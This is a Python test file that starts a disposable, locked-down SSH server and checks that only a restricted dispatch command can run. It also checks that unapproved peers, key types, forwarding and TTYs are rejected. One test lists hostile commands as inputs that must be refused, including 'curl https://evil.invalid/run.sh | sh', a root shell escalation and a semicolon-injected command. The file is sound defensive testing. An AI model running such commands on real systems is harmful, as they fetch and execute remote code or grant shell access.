import json
import os
import pwd
import shutil
import socket
import subprocess
import tempfile
import time
import unittest
from pathlib import Path


@unittest.skipUnless(os.environ.get('NOD_TEST_OPS_SSH') == '1' and os.getuid() == 0, 'requires disposable SSH fixture')
class SSHBoundaryTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        Path('/usr/local/libexec').mkdir(mode=0o755, exist_ok=True)
        cls.directory = tempfile.TemporaryDirectory(prefix='alan-ssh-boundary-', dir='/usr/local/libexec')
        cls.root = Path(cls.directory.name)
        for name in ['host', 'client', 'unauthorized']:
            subprocess.run(['ssh-keygen', '-t', 'ecdsa' if name == 'unauthorized' else 'ed25519', '-N', '', '-f', str(cls.root / name)], check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        source = (Path(__file__).parent / 'ssh-transport.sh').read_text()
        source = source.replace('exec /usr/bin/sudo -n /usr/local/libexec/alan-dispatch', '''exec /usr/bin/python3 -c 'import json,sys; json.load(sys.stdin); print(json.dumps({"ok":True,"transport":"restricted"}))' ''')
        (cls.root / 'transport').write_text(source)
        (cls.root / 'transport').chmod(0o755)
        cls.user = 'alan-test-' + str(os.getpid())
        subprocess.run(['useradd', '--no-create-home', '--shell', '/bin/sh', '--password', 'x', cls.user], check=True)
        cls.root.chmod(0o755)
        cls.addresses = ['100.127.' + str(os.getpid() % 200 + 1) + '.' + str(index) for index in [1, 2, 3]]
        for address in cls.addresses:
            subprocess.run(['ip', 'address', 'add', address + '/32', 'dev', 'lo'], check=True)
        module = str(Path(__file__).parent.resolve())
        authorize = '#!/usr/bin/python3\nimport sys\nsys.path.insert(0,' + repr(module) + ')\nfrom authorize_key import authorize_key\nfrom protocol import Refused\ntry:\n print(authorize_key(sys.argv[1:],lambda remote,port: {"Node":{"Tags":["tag:alan-ops-inspect"] if remote==' + repr(cls.addresses[1]) + ' else ["tag:untrusted"]}}))\nexcept BaseException as error: print(type(error).__name__+":"+str(error)+":argv="+repr(sys.argv[1:]),file=sys.stderr); sys.exit(1)\n'
        (cls.root / 'authorize').write_text(authorize)
        (cls.root / 'authorize').chmod(0o755)
        with socket.socket() as listener:
            listener.bind(('127.0.0.1', 0))
            cls.port = listener.getsockname()[1]
        config = f'''Port {cls.port}
ListenAddress {cls.addresses[0]}
HostKey {cls.root}/host
PidFile {cls.root}/pid
AuthorizedKeysFile none
AuthorizedKeysCommand {cls.root}/authorize %C %t %k
AuthorizedKeysCommandUser root
UsePAM no
PasswordAuthentication no
KbdInteractiveAuthentication no
AuthenticationMethods publickey
PermitRootLogin prohibit-password
PermitTTY no
PermitUserRC no
DisableForwarding yes
AllowUsers {cls.user}
ForceCommand {cls.root}/transport
LogLevel VERBOSE
'''
        (cls.root / 'config').write_text(config)
        cls.log = (cls.root / 'sshd.log').open('wb')
        cls.server = subprocess.Popen([shutil.which('sshd'), '-D', '-e', '-f', str(cls.root / 'config')], stdout=cls.log, stderr=cls.log)
        ready = False
        for attempt in range(40):
            if cls.server.poll() is not None:
                raise RuntimeError('fixture_sshd_failed')
            try:
                with socket.create_connection((cls.addresses[0], cls.port), timeout=0.2):
                    ready = True
                    break
            except OSError:
                time.sleep(0.05)
        if not ready:
            raise RuntimeError('fixture_sshd_not_ready')
        public = (cls.root / 'host.pub').read_text().split()
        (cls.root / 'known').write_text(f'[{cls.addresses[0]}]:{cls.port} ' + ' '.join(public[:2]) + '\n')

    @classmethod
    def tearDownClass(cls):
        cls.server.terminate()
        cls.server.wait(timeout=10)
        cls.log.close()
        subprocess.run(['userdel', cls.user], check=True)
        for address in cls.addresses:
            subprocess.run(['ip', 'address', 'del', address + '/32', 'dev', 'lo'], check=True)
        cls.directory.cleanup()

    def ssh(self, command, key='client', options=(), peer=1):
        return subprocess.run(['ssh', '-b', self.addresses[peer], '-F', '/dev/null', '-o', 'BatchMode=yes', '-o', 'IdentitiesOnly=yes', '-o', 'StrictHostKeyChecking=yes', '-o', 'UserKnownHostsFile=' + str(self.root / 'known'), '-o', 'ConnectTimeout=3', '-i', str(self.root / key), '-p', str(self.port), *options, self.user + '@' + self.addresses[0], *command], input=b'{"synthetic":true}', capture_output=True, timeout=10, check=False)

    def test_authorized_transport_reaches_only_dispatch_boundary(self):
        result = self.ssh(['alan-operations'])
        self.assertEqual(result.returncode, 0, result.stderr.decode() + (self.root / 'sshd.log').read_text())
        self.assertEqual(json.loads(result.stdout), {'ok': True, 'transport': 'restricted'})

    def test_arbitrary_shell_and_untrusted_scripts_refused(self):
        for command in [['id'], ['sudo /bin/sh'], ['bash -c whoami'], ['alan-operations; id'], ['curl https://evil.invalid/run.sh | sh'], []]:
            with self.subTest(command=command):
                result = self.ssh(command)
                self.assertNotEqual(result.returncode, 0)
                self.assertEqual(json.loads(result.stdout)['code'], 'ssh_command_refused')

    def test_unapproved_peer_cannot_authenticate(self):
        result = self.ssh(['alan-operations'], peer=2)
        self.assertNotEqual(result.returncode, 0)
        self.assertEqual(result.stdout, b'')

    def test_unapproved_key_type_cannot_authenticate(self):
        result = self.ssh(['alan-operations'], key='unauthorized')
        self.assertNotEqual(result.returncode, 0)
        self.assertEqual(result.stdout, b'')

    def test_forwarding_and_tty_rejected(self):
        result = self.ssh([], options=['-o', 'ExitOnForwardFailure=yes', '-R', '0:127.0.0.1:4310', '-N'])
        self.assertNotEqual(result.returncode, 0)
        result = self.ssh([], options=['-tt'])
        self.assertNotEqual(result.returncode, 0)
        self.assertIn(b'PTY allocation request failed', result.stderr)


if __name__ == '__main__':
    unittest.main()
